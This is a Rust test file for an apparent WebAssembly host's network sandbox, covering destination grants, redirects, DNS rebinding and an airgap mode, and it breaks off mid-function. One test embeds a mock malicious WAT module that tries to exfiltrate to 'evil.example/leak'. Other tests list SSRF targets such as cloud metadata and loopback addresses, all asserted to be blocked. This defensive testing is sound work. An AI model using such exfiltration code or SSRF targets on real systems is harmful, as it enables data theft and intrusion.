use wasos_protocol::{NetError, NetMethod, NetRequest, NetUrl, RequestKind};

#[cfg(feature = "net")]
fn boot_output(features: &str) -> String {
    let output = std::process::Command::new(env!("CARGO"))
        .current_dir(env!("CARGO_MANIFEST_DIR"))
        .args([
            "run",
            "--quiet",
            "--offline",
            "--locked",
            "--no-default-features",
            "--features",
            features,
        ])
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8(output.stdout).unwrap()
}

#[test]
fn net_feature() {
    #[cfg(not(feature = "net"))]
    {
        let host = wasos_app::boot().unwrap();
        assert!(!host.provider_ids().contains(&10));
        assert_eq!(host.net_stats(), Err(NetError::Unavailable));
        let s = host.open_session().unwrap();
        assert_eq!(
            host.allow_net_destination(s.id(), "api.example", 443),
            Err(NetError::Unavailable)
        );
        let req = NetRequest {
            kind: RequestKind::AppFetch,
            method: NetMethod::Get,
            url: NetUrl::parse_https("https://api.example/data").unwrap(),
        };
        let _ = (&req.kind, &req.method, &req.url);
    }

    #[cfg(feature = "net")]
    {
        use std::net::{IpAddr, Ipv4Addr};
        use wasos_protocol::NetResponse;

        for (features, expected) in [
            ("", "WasOS: 0 providers\n"),
            ("net", "WasOS: 1 providers\nprovider 10\n"),
            ("alpha,net", "WasOS: 2 providers\nprovider 1\nprovider 10\n"),
            ("beta,net", "WasOS: 2 providers\nprovider 2\nprovider 10\n"),
            (
                "alpha,beta,net",
                "WasOS: 3 providers\nprovider 1\nprovider 2\nprovider 10\n",
            ),
        ] {
            assert_eq!(boot_output(features), expected);
        }
        if cfg!(all(
            feature = "worker-process",
            feature = "shell",
            feature = "data-plane",
            feature = "surface",
            feature = "input",
            feature = "fs"
        )) {
            assert_eq!(
                boot_output("alpha,beta,worker-process,shell,data-plane,surface,input,fs,net"),
                "WasOS: 9 providers\nprovider 1\nprovider 2\nprovider 4\nprovider 5\nprovider 6\nprovider 7\nprovider 8\nprovider 9\nprovider 10\n"
            );
        }

        let empty = wasos_app::Host::default();
        assert_eq!(empty.net_stats(), Err(NetError::Unavailable));

        let host = wasos_app::boot().unwrap();
        assert!(host.provider_ids().contains(&10));
        assert!(host.install_net().is_err());

        let sim = wasos_net::SimNetwork::default();
        sim.set_dns(
            "api.example",
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))],
        );
        sim.add_route(
            "api.example",
            443,
            "/data",
            NetResponse {
                status: 200,
                location: None,
                body: b"ok-net".to_vec(),
            },
        );

        let s1 = host.open_session().unwrap();
        let s1_id = s1.id();
        host.allow_net_destination(s1_id, "api.example", 443)
            .unwrap();
        assert_eq!(
            host.net_stats(),
            Ok(wasos_app::NetStats { total_grants: 1 })
        );
        assert_eq!(host.net_grant_count(s1_id), Ok(1));

        let req = NetRequest {
            kind: RequestKind::AppFetch,
            method: NetMethod::Get,
            url: NetUrl::parse_https("https://api.example/data").unwrap(),
        };
        let resp = host.net_fetch(s1_id, &req, &sim, &sim).unwrap();
        assert_eq!(resp.status, 200);
        assert_eq!(resp.body, b"ok-net");

        drop(s1);
        assert_eq!(
            host.net_stats(),
            Ok(wasos_app::NetStats { total_grants: 0 })
        );
        assert_eq!(
            host.net_fetch(s1_id, &req, &sim, &sim),
            Err(NetError::UnauthorizedDestination)
        );
    }
}

#[cfg(feature = "net")]
#[test]
fn approved_destination() {
    use std::net::{IpAddr, Ipv4Addr, SocketAddr};
    use wasos_protocol::NetResponse;

    let host = wasos_app::boot().unwrap();
    let s1 = host.open_session().unwrap();
    let s2 = host.open_session().unwrap();
    let s1_id = s1.id();
    let s2_id = s2.id();

    let sim = wasos_net::SimNetwork::default();
    let api_ip = IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34));
    let cdn_ip = IpAddr::V4(Ipv4Addr::new(198, 41, 0, 4));
    let host_ip = IpAddr::V4(Ipv4Addr::new(1, 1, 1, 1));
    sim.set_dns("api.example", vec![api_ip]);
    sim.set_dns("cdn.example", vec![cdn_ip]);
    sim.set_dns("host.example", vec![host_ip]);

    sim.add_route(
        "api.example",
        443,
        "/data",
        NetResponse {
            status: 200,
            location: None,
            body: b"approved-payload".to_vec(),
        },
    );
    sim.add_route(
        "cdn.example",
        443,
        "/v1",
        NetResponse {
            status: 302,
            location: Some("https://api.example/data".to_owned()),
            body: Vec::new(),
        },
    );
    sim.add_route(
        "host.example",
        443,
        "/app.wasm",
        NetResponse {
            status: 200,
            location: None,
            body: b"\0asm".to_vec(),
        },
    );

    host.allow_net_destination(s1_id, "api.example", 443)
        .unwrap();
    host.allow_net_destination(s1_id, "cdn.example", 443)
        .unwrap();
    assert_eq!(host.net_grant_count(s1_id), Ok(2));
    assert_eq!(host.net_grant_count(s2_id), Ok(0));

    let direct_req = NetRequest {
        kind: RequestKind::AppFetch,
        method: NetMethod::Get,
        url: NetUrl::parse_https("https://api.example/data").unwrap(),
    };
    let direct_resp = host.net_fetch(s1_id, &direct_req, &sim, &sim).unwrap();
    assert_eq!(direct_resp.status, 200);
    assert_eq!(direct_resp.body, b"approved-payload");

    let redirect_req = NetRequest {
        kind: RequestKind::AppFetch,
        method: NetMethod::Get,
        url: NetUrl::parse_https("https://cdn.example/v1").unwrap(),
    };
    let redirect_resp = host.net_fetch(s1_id, &redirect_req, &sim, &sim).unwrap();
    assert_eq!(redirect_resp.status, 200);
    assert_eq!(redirect_resp.body, b"approved-payload");

    let nav_req = NetRequest {
        kind: RequestKind::HostNavigation,
        method: NetMethod::Get,
        url: NetUrl::parse_https("https://host.example/app.wasm").unwrap(),
    };
    let nav_resp = host.net_fetch(s1_id, &nav_req, &sim, &sim).unwrap();
    assert_eq!(nav_resp.status, 200);
    assert_eq!(nav_resp.body, b"\0asm");

    assert_eq!(
        host.net_fetch(s2_id, &direct_req, &sim, &sim),
        Err(NetError::UnauthorizedDestination)
    );
    host.allow_net_destination(s2_id, "api.example", 443)
        .unwrap();
    assert_eq!(
        host.net_stats(),
        Ok(wasos_app::NetStats { total_grants: 3 })
    );
    assert_eq!(
        host.net_fetch(s2_id, &direct_req, &sim, &sim).unwrap().body,
        b"approved-payload"
    );

    let expected_conns = vec![
        SocketAddr::new(api_ip, 443),
        SocketAddr::new(cdn_ip, 443),
        SocketAddr::new(api_ip, 443),
        SocketAddr::new(host_ip, 443),
        SocketAddr::new(api_ip, 443),
    ];
    assert_eq!(sim.connections(), expected_conns);

    drop(s1);
    assert_eq!(
        host.net_stats(),
        Ok(wasos_app::NetStats { total_grants: 1 })
    );
    assert_eq!(
        host.net_fetch(s2_id, &direct_req, &sim, &sim).unwrap().body,
        b"approved-payload"
    );

    drop(s2);
    assert_eq!(
        host.net_stats(),
        Ok(wasos_app::NetStats { total_grants: 0 })
    );
    assert_eq!(host.active_sessions(), 0);
}

#[cfg(feature = "net")]
#[test]
fn blocked_destination() {
    use std::net::{IpAddr, Ipv4Addr};
    use wasos_protocol::NetResponse;

    let host = wasos_app::boot().unwrap();
    let s_evil = host.open_session().unwrap();
    let s_good = host.open_session().unwrap();
    let evil_id = s_evil.id();
    let good_id = s_good.id();

    let sim = wasos_net::SimNetwork::default();
    let public_ip = IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34));
    let safe_ip = IpAddr::V4(Ipv4Addr::new(1, 1, 1, 1));
    sim.set_dns("good.example", vec![safe_ip]);
    sim.set_dns("public-ungranted.example", vec![public_ip]);
    sim.set_dns_sequence(
        "rebind.example",
        vec![
            vec![public_ip],
            vec![IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1))],
            vec![public_ip, IpAddr::V4(Ipv4Addr::new(10, 0, 0, 1))],
        ],
    );
    sim.set_dns("hop.example", vec![public_ip]);
    sim.set_dns("other.example", vec![public_ip]);

    sim.add_route(
        "good.example",
        443,
        "/ok",
        NetResponse {
            status: 200,
            location: None,
            body: b"safe-ok".to_vec(),
        },
    );
    sim.add_route(
        "rebind.example",
        443,
        "/ping",
        NetResponse {
            status: 200,
            location: None,
            body: b"step-1".to_vec(),
        },
    );
    sim.add_route(
        "hop.example",
        443,
        "/to-local",
        NetResponse {
            status: 302,
            location: Some("https://127.0.0.1/admin".to_owned()),
            body: Vec::new(),
        },
    );
    sim.add_route(
        "hop.example",
        443,
        "/to-http",
        NetResponse {
            status: 302,
            location: Some("http://good.example/plain".to_owned()),
            body: Vec::new(),
        },
    );
    sim.add_route(
        "hop.example",
        443,
        "/to-ungranted",
        NetResponse {
            status: 302,
            location: Some("https://other.example/secret".to_owned()),
            body: Vec::new(),
        },
    );

    host.allow_net_destination(good_id, "good.example", 443)
        .unwrap();

    let ungranted = NetRequest {
        kind: RequestKind::AppFetch,
        method: NetMethod::Get,
        url: NetUrl::parse_https("https://public-ungranted.example/x").unwrap(),
    };
    assert_eq!(
        host.net_fetch(evil_id, &ungranted, &sim, &sim),
        Err(NetError::UnauthorizedDestination)
    );

    for url in [
        "https://127.0.0.1/admin",
        "https://10.0.0.1/meta",
        "https://169.254.169.254/latest/meta-data",
        "https://[::1]/local",
        "https://[fc00::1]/ula",
        "https://[fe80::1]/ll",
        "https://[::ffff:127.0.0.1]/mapped",
        "https://[::ffff:192.168.1.5]/mapped-priv",
        "https://[64:ff9b::10.0.0.1]/nat64",
    ] {
        let req = NetRequest {
            kind: RequestKind::HostNavigation,
            method: NetMethod::Get,
            url: NetUrl::parse_https(url).unwrap(),
        };
        assert_eq!(
            host.net_fetch(evil_id, &req, &sim, &sim),
            Err(NetError::BlockedDestination),
            "debió bloquear {url}"
        );
    }

    assert_eq!(
        NetUrl::parse_https("http://good.example/ok"),
        Err(NetError::UnsupportedScheme)
    );
    assert_eq!(
        NetUrl::parse_https("https://user:pass@good.example/ok"),
        Err(NetError::InvalidUrl)
    );

    host.allow_net_destination(evil_id, "rebind.example", 443)
        .unwrap();
    let rebind_req = NetRequest {
        kind: RequestKind::AppFetch,
        method: NetMethod::Get,
        url: NetUrl::parse_https("https://rebind.example/ping").unwrap(),
    };
    assert_eq!(
        host.net_fetch(evil_id, &rebind_req, &sim, &sim)
            .unwrap()
            .body,
        b"step-1"
    );
    assert_eq!(
        host.net_fetch(evil_id, &rebind_req, &sim, &sim),
        Err(NetError::BlockedDestination)
    );
    assert_eq!(
        host.net_fetch(evil_id, &rebind_req, &sim, &sim),
        Err(NetError::BlockedDestination)
    );

    host.allow_net_destination(evil_id, "hop.example", 443)
        .unwrap();
    for (path, expected_err) in [
        ("https://hop.example/to-local", NetError::BlockedDestination),
        ("https://hop.example/to-http", NetError::UnsupportedScheme),
        (
            "https://hop.example/to-ungranted",
            NetError::UnauthorizedDestination,
        ),
    ] {
        let req = NetRequest {
            kind: RequestKind::AppFetch,
            method: NetMethod::Get,
            url: NetUrl::parse_https(path).unwrap(),
        };
        assert_eq!(host.net_fetch(evil_id, &req, &sim, &sim), Err(expected_err));
    }

    drop(s_evil);
    assert_eq!(
        host.net_fetch(evil_id, &rebind_req, &sim, &sim),
        Err(NetError::UnauthorizedDestination)
    );

    let good_req = NetRequest {
        kind: RequestKind::AppFetch,
        method: NetMethod::Get,
        url: NetUrl::parse_https("https://good.example/ok").unwrap(),
    };
    assert_eq!(
        host.net_fetch(good_id, &good_req, &sim, &sim).unwrap().body,
        b"safe-ok"
    );

    let conns = sim.connections();
    assert!(!conns.is_empty());
    assert!(conns.iter().all(|addr| wasos_net::is_public_ip(addr.ip())));

    drop(s_good);
    assert_eq!(
        host.net_stats(),
        Ok(wasos_app::NetStats { total_grants: 0 })
    );
    assert_eq!(host.active_sessions(), 0);
}

#[cfg(all(
    feature = "abi",
    feature = "net",
    feature = "https",
    feature = "nav",
    feature = "shell",
    feature = "cache",
    feature = "fs",
    feature = "surface"
))]
mod airgap_tests {
    use std::collections::BTreeMap;
    use std::net::{IpAddr, Ipv4Addr, SocketAddr};
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::thread;
    use std::time::{Duration, Instant};
    use wasos_protocol::{
        AbiNavRequest, EgressMode, FetchDnsResolver, FetchError, FetchLimits, FetchMethod,
        FetchRequest, FetchTransport, FileRights, HttpsError, LoadError, NetError, NetMethod,
        NetRequest, NetResponse, NetUrl, Rect, RequestKind, VerifiedOrigin, WsConnection, WsError,
        WsLimits, WsMessage, WsTransport, WsUrl,
    };

    struct StaticDns {
        entries: BTreeMap<String, Vec<IpAddr>>,
    }

    impl FetchDnsResolver for StaticDns {
        fn resolve(&self, host: &str) -> Result<Vec<IpAddr>, FetchError> {
            self.entries
                .get(&host.to_ascii_lowercase())
                .cloned()
                .ok_or(FetchError::TransportFailed)
        }
    }

    struct CountingFetchTransport {
        calls: Arc<AtomicUsize>,
        slow: bool,
    }

    impl FetchTransport for CountingFetchTransport {
        fn send_fetch(
            &self,
            _resolved: SocketAddr,
            _req: &FetchRequest,
            _limits: FetchLimits,
            cancelled: &AtomicBool,
        ) -> Result<(u16, Option<String>, Vec<u8>), FetchError> {
            self.calls.fetch_add(1, Ordering::SeqCst);
            if self.slow {
                let deadline = Instant::now() + Duration::from_secs(2);
                while !cancelled.load(Ordering::Acquire) && Instant::now() < deadline {
                    thread::sleep(Duration::from_millis(5));
                }
                return Err(FetchError::Cancelled);
            }
            Ok((200, Some("text/plain".to_owned()), b"ok".to_vec()))
        }
    }

    struct DummyWsConn;

    impl WsConnection for DummyWsConn {
        fn send_message(&mut self, _msg: &WsMessage) -> Result<(), WsError> {
            Ok(())
        }
        fn recv_message(&mut self, _max_bytes: usize) -> Result<Option<WsMessage>, WsError> {
            Ok(None)
        }
        fn close(&mut self) {}
    }

    struct CountingWsTransport {
        calls: Arc<AtomicUsize>,
    }

    impl WsTransport for CountingWsTransport {
        fn connect(
            &self,
            _resolved: SocketAddr,
            _url: &WsUrl,
            _limits: WsLimits,
            _cancelled: &AtomicBool,
        ) -> Result<Box<dyn WsConnection>, WsError> {
            self.calls.fetch_add(1, Ordering::SeqCst);
            Ok(Box::new(DummyWsConn))
        }
    }

    fn temp_dir(prefix: &str) -> std::path::PathBuf {
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("{prefix}-{}-{nanos}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn airgap_local_file_offline_work() {
        let dir = temp_dir("wasos-airgap-local");
        // 4 bytes RGBA leídos del archivo confidencial: [17, 136, 68, 255]
        let secret: [u8; 4] = [0x11, 0x88, 0x44, 0xFF];
        std::fs::write(dir.join("secreto.bin"), secret).unwrap();

        let host = wasos_app::boot().unwrap();
        let origin = VerifiedOrigin::local("offline.wasm").unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 56, 2, 2).unwrap())
            .unwrap();

        let wasm = wat::parse_str(
            r#"(module
                (import "wasos_v1" "input_poll" (func $input_poll (param i32) (result i32)))
                (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
                (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
                (import "wasos_v1" "surface_present" (func $surface_present (param i32 i32 i32) (result i32)))
                (memory (export "memory") 1)
                (global $next_req (mut i64) (i64.const 1))
                (func $fs_pick_open (param $rights i32) (result i64)
                    (local $req i64)
                    (local.set $req (global.get $next_req))
                    (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                    (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
                    (i64.store (i32.const 8192) (local.get $req))
                    (i32.store16 (i32.const 8200) (i32.const 1))
                    (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $rights)))
                    (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                    (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
                    (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
                    (i64.load (i32.const 8272))
                )
                (func $fs_read (param $h i64) (param $off i64) (param $out_ptr i32) (param $out_cap i32) (result i32)
                    (local $req i64)
                    (local.set $req (global.get $next_req))
                    (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                    (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
                    (i64.store (i32.const 8192) (local.get $req))
                    (i32.store16 (i32.const 8200) (i32.const 3))
                    (i64.store (i32.const 8208) (local.get $h))
                    (i64.store (i32.const 8216) (local.get $off))
                    (i32.store (i32.const 8248) (local.get $out_ptr))
                    (i32.store (i32.const 8252) (local.get $out_cap))
                    (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
                    (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
                    (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i32.load (i32.const 8264)))))
                    (i32.wrap_i64 (i64.load (i32.const 8272)))
                )
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_frame") (param i32)
                    (local $h i64)
                    (local $n i32)
                    (drop (call $input_poll (i32.const 64)))
                    (local.set $h (call $fs_pick_open (i32.const 0)))
                    (if (i64.gt_s (local.get $h) (i64.const 0))
                        (then
                            (local.set $n (call $fs_read (local.get $h) (i64.const 0) (i32.const 0) (i32.const 4)))
                            (if (i32.eq (local.get $n) (i32.const 4))
                                (then
                                    (i32.store (i32.const 4) (i32.load (i32.const 0)))
                                    (i32.store (i32.const 8) (i32.load (i32.const 0)))
                                    (i32.store (i32.const 12) (i32.load (i32.const 0)))
                                    (drop (call $surface_present (i32.const 0) (i32.const 2) (i32.const 2)))
                                )
                            )
                        )
                    )
                )
            )"#,
        )
        .unwrap();

        let loaded = host
            .load_local_wasm(sid, origin, &wasm, 2, 2, None)
            .unwrap();

        let fetch_calls = Arc::new(AtomicUsize::new(0));
        let ws_calls = Arc::new(AtomicUsize::new(0));
        host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
            calls: Arc::clone(&fetch_calls),
            slow: false,
        }))
        .unwrap();
        host.set_net_ws_transport(Arc::new(CountingWsTransport {
            calls: Arc::clone(&ws_calls),
        }))
        .unwrap();

        assert!(host.set_session_airgap(sid, true));
        assert!(host.is_session_airgap(sid));
        assert_eq!(host.session_egress_mode(sid), EgressMode::Airgap);
        assert_eq!(host.net_grant_count(sid), Ok(0));

        host.queue_picked_file(sid, &dir, "secreto.bin", FileRights::Read)
            .unwrap();

        let _ = host.focus_session(sid);
        let rep = host
            .step_interactive_session_with_events(
                sid,
                loaded.instance,
                surf,
                16,
                16,
                &[wasos_protocol::AbiEvent {
                    kind: wasos_protocol::AbiEventKind::MouseDown,
                    a: 1,
                    b: 1,
                    c: 0,
                }],
            )
            .unwrap();
        assert_eq!(
            rep.presented.as_ref().map(|(w, h, _)| (*w, *h)),
            Some((2, 2))
        );
        let fb = host.surface_framebuffer(sid, surf).unwrap().unwrap();
        assert_eq!(&fb[0..4], &secret);
        assert_eq!(&fb[4..8], &secret);
        assert_eq!(fetch_calls.load(Ordering::SeqCst), 0);
        assert_eq!(ws_calls.load(Ordering::SeqCst), 0);

        // Respaldo de namespace de red vacío en Linux cuando hay proceso hijo.
        #[cfg(target_os = "linux")]
        if let Ok(Some(pid)) = host.abi_child_pid(sid, loaded.instance) {
            let host_ns = std::fs::read_link("/proc/self/ns/net").unwrap();
            let child_ns = std::fs::read_link(format!("/proc/{pid}/ns/net")).unwrap();
            assert_ne!(
                host_ns, child_ns,
                "wasos-abi-child debe ejecutarse en CLONE_NEWNET aislado"
            );
        }

        host.close_tab(tab).unwrap();
        assert!(!host.is_session_airgap(sid));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn airgap_exfiltration_attack() {
        let host = wasos_app::boot().unwrap();
        let evil_origin = VerifiedOrigin::https("evil.example", None).unwrap();
        let victim_tab = host.open_tab(evil_origin.clone()).unwrap();
        let victim = host.tab_session(victim_tab).unwrap();
        let victim_surf = host
            .create_tab_surface(victim_tab, Rect::new(0, 56, 4, 4).unwrap())
            .unwrap();

        let neighbor_origin = VerifiedOrigin::https("good.example", None).unwrap();
        let neighbor_tab = host.open_tab(neighbor_origin).unwrap();
        let neighbor = host.tab_session(neighbor_tab).unwrap();

        let public_ip = IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34));
        let mut dns_map = BTreeMap::new();
        dns_map.insert("evil.example".to_owned(), vec![public_ip]);
        let dns = Arc::new(StaticDns { entries: dns_map });
        let fetch_calls = Arc::new(AtomicUsize::new(0));
        let ws_calls = Arc::new(AtomicUsize::new(0));
        host.set_net_fetch_dns_resolver(Arc::clone(&dns) as Arc<dyn FetchDnsResolver>)
            .unwrap();
        host.set_net_ws_dns_resolver(Arc::clone(&dns) as Arc<dyn FetchDnsResolver>)
            .unwrap();
        host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
            calls: Arc::clone(&fetch_calls),
            slow: true,
        }))
        .unwrap();
        host.set_net_ws_transport(Arc::new(CountingWsTransport {
            calls: Arc::clone(&ws_calls),
        }))
        .unwrap();

        // Conceder red y dejar un fetch en vuelo y un WS abierto en `victim`.
        host.allow_net_destination(victim, "evil.example", 443)
            .unwrap();
        assert_eq!(host.net_grant_count(victim), Ok(1));
        host.host_navigate(
            victim,
            evil_origin.clone(),
            wasos_protocol::AppRoute::parse("/index.wasm").unwrap(),
        )
        .unwrap();
        let fetch_req = FetchRequest::new(
            NetUrl::parse_https("https://evil.example/slow").unwrap(),
            FetchMethod::Get,
            Vec::new(),
            Vec::new(),
        );
        let _inflight_id = host.start_dynamic_fetch(victim, fetch_req.clone()).unwrap();
        let ws_url = WsUrl::parse("wss://evil.example/leak").unwrap();
        let _ws_id = host.open_dynamic_ws(victim, ws_url.clone()).unwrap();
        assert_eq!(host.fetch_stats().unwrap().inflight_requests, 1);
        assert_eq!(host.ws_stats().unwrap().active_channels, 1);

        // Esperar a que el fetch previo entre al transporte antes de fijar la línea base.
        let wait_deadline = Instant::now() + Duration::from_millis(500);
        while fetch_calls.load(Ordering::SeqCst) == 0 && Instant::now() < wait_deadline {
            thread::sleep(Duration::from_millis(2));
        }

        // Activar Modo Estanco: revocación inmediata de grants, fetches y WS.
        assert!(host.set_session_airgap(victim, true));
        assert!(host.is_session_airgap(victim));
        assert_eq!(host.session_egress_mode(victim), EgressMode::Airgap);
        assert_eq!(host.net_grant_count(victim), Ok(0));
        assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);
        assert_eq!(host.ws_stats().unwrap().active_channels, 0);

        let fetch_base = fetch_calls.load(Ordering::SeqCst);
        let ws_base = ws_calls.load(Ordering::SeqCst);

        // App maliciosa que intenta exfiltrar por Fetch, WsOpen y nav_request.
        let wasm = wat::parse_str(
            r#"(module
                (import "wasos_v1" "input_poll" (func $input_poll (param i32) (result i32)))
                (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
                (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
                (import "wasos_v1" "nav_request" (func $nav_request (param i32 i32 i32) (result i32)))
                (import "wasos_v1" "log" (func $log (param i32 i32) (result i32)))
                (memory (export "memory") 1)
                (data (i32.const 0) "https://evil.example/leak")
                (data (i32.const 64) "wss://evil.example/leak")
                (data (i32.const 128) "F_BLK")
                (data (i32.const 140) "W_BLK")
                (global $next_req (mut i64) (i64.const 1))
                (func $fetch_start (param $m i32) (param $up i32) (param $ul i32) (param $op i32) (param $oc i32) (result i64)
                    (local $req i64)
                    (local.set $req (global.get $next_req))
                    (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                    (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
                    (i64.store (i32.const 8192) (local.get $req))
                    (i32.store16 (i32.const 8200) (i32.const 20))
                    (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $m)))
                    (i32.store (i32.const 8240) (local.get $up))
                    (i32.store (i32.const 8244) (local.get $ul))
                    (i32.store (i32.const 8248) (local.get $op))
                    (i32.store (i32.const 8252) (local.get $oc))
                    (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                    (if (i32.gt_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0))
                        (then (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264)))))))
                    )
                    (local.get $req)
                )
                (func $ws_open (param $up i32) (param $ul i32) (result i64)
                    (local $req i64)
                    (local.set $req (global.get $next_req))
                    (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                    (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
                    (i64.store (i32.const 8192) (local.get $req))
                    (i32.store16 (i32.const 8200) (i32.const 21))
                    (i32.store (i32.const 8240) (local.get $up))
                    (i32.store (i32.const 8244) (local.get $ul))
                    (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                    (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
                    (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
                    (i64.load (i32.const 8272))
                )
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_frame") (param i32)
                    (drop (call $input_poll (i32.const 256)))
                    (if (i64.eq (call $fetch_start (i32.const 1) (i32.const 0) (i32.const 25) (i32.const 0) (i32.const 0)) (i64.const -2))
                        (then (drop (call $log (i32.const 128) (i32.const 5))))
                    )
                    (if (i64.eq (call $ws_open (i32.const 64) (i32.const 23)) (i64.const -2))
                        (then (drop (call $log (i32.const 140) (i32.const 5))))
                    )
                    (drop (call $nav_request (i32.const 1) (i32.const 0) (i32.const 25)))
                )
            )"#,
        )
        .unwrap();
        let loaded = host
            .load_local_wasm(victim, evil_origin.clone(), &wasm, 4, 4, None)
            .unwrap();
        let _ = host.focus_session(victim);
        let rep = host
            .step_interactive_session_with_events(
                victim,
                loaded.instance,
                victim_surf,
                16,
                16,
                &[wasos_protocol::AbiEvent {
                    kind: wasos_protocol::AbiEventKind::MouseDown,
                    a: 1,
                    b: 1,
                    c: 0,
                }],
            )
            .unwrap();

        assert!(
            rep.logs.iter().any(|l| l == "F_BLK"),
            "fetch_start debe devolver -2"
        );
        assert!(
            rep.logs.iter().any(|l| l == "W_BLK"),
            "ws_open debe devolver -2"
        );
        assert_eq!(
            rep.nav_request, None,
            "nav_request debe descartarse en modo estanco"
        );
        assert_eq!(fetch_calls.load(Ordering::SeqCst), fetch_base);
        assert_eq!(ws_calls.load(Ordering::SeqCst), ws_base);

        // Verificar también todas las APIs del host en modo estanco.
        let sim = wasos_net::SimNetwork::default();
        sim.set_dns("evil.example", vec![public_ip]);
        sim.set_dns("good.example", vec![public_ip]);
        sim.add_route(
            "good.example",
            443,
            "/ok",
            NetResponse {
                status: 200,
                location: None,
                body: b"neighbor-ok".to_vec(),
            },
        );

        assert_eq!(
            host.allow_net_destination(victim, "evil.example", 443),
            Err(NetError::BlockedDestination)
        );
        let net_req = NetRequest {
            kind: RequestKind::AppFetch,
            method: NetMethod::Get,
            url: NetUrl::parse_https("https://evil.example/leak").unwrap(),
        };
        assert_eq!(
            host.net_fetch(victim, &net_req, &sim, &sim),
            Err(NetError::BlockedDestination)
        );
        assert!(sim.connections().is_empty());
        assert_eq!(
            host.start_dynamic_fetch(victim, fetch_req),
            Err(FetchError::BlockedDestination)
        );
        assert_eq!(
            host.open_dynamic_ws(victim, ws_url),
            Err(WsError::BlockedDestination)
        );
        assert_eq!(
            host.https_download(
                victim,
                SocketAddr::new(public_ip, 443),
                &NetUrl::parse_https("https://evil.example/leak").unwrap(),
            ),
            Err(HttpsError::Unavailable)
        );
        assert_eq!(
            host.navigate_and_load_wasm(
                victim,
                SocketAddr::new(public_ip, 443),
                "https://evil.example/next.wasm",
                4,
                4,
                None,
                None,
            ),
            Err(LoadError::ForbiddenDestination)
        );
        let nav_req = AbiNavRequest::CrossOrigin {
            url: NetUrl::parse_https("https://evil.example/leak").unwrap(),
        };
        assert_eq!(
            host.evaluate_nav_request_for_session(victim, &evil_origin, &nav_req),
            Err(LoadError::ForbiddenDestination)
        );

        // Aislamiento por pestaña: `neighbor` sigue operando normalmente.
        assert!(!host.is_session_airgap(neighbor));
        host.allow_net_destination(neighbor, "good.example", 443)
            .unwrap();
        let ok_req = NetRequest {
            kind: RequestKind::AppFetch,
            method: NetMethod::Get,
            url: NetUrl::parse_https("https://good.example/ok").unwrap(),
        };
        assert_eq!(
            host.net_fetch(neighbor, &ok_req, &sim, &sim).unwrap().body,
            b"neighbor-ok"
        );

        // Fail-closed: desactivar modo estanco no restaura los permisos revocados.
        assert!(!host.set_session_airgap(victim, false));
        assert!(!host.is_session_airgap(victim));
        assert_eq!(host.net_grant_count(victim), Ok(0));

        host.close_tab(victim_tab).unwrap();
        host.close_tab(neighbor_tab).unwrap();
    }
}

#[cfg(all(feature = "net", feature = "nav", feature = "abi"))]
fn free_loopback_port() -> u16 {
    let listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
    let port = listener.local_addr().unwrap().port();
    assert!(port >= wasos_protocol::LOCAL_PORT_MIN);
    drop(listener);
    port
}

#[cfg(all(feature = "net", feature = "nav", feature = "abi"))]
fn local_server_echo_wasm(host_str: &str, port: u16) -> Vec<u8> {
    let hbytes = host_str.as_bytes();
    let hlen = hbytes.len();
    let mut escaped = String::new();
    for &b in hbytes {
        escaped.push_str(&format!("\\{b:02x}"));
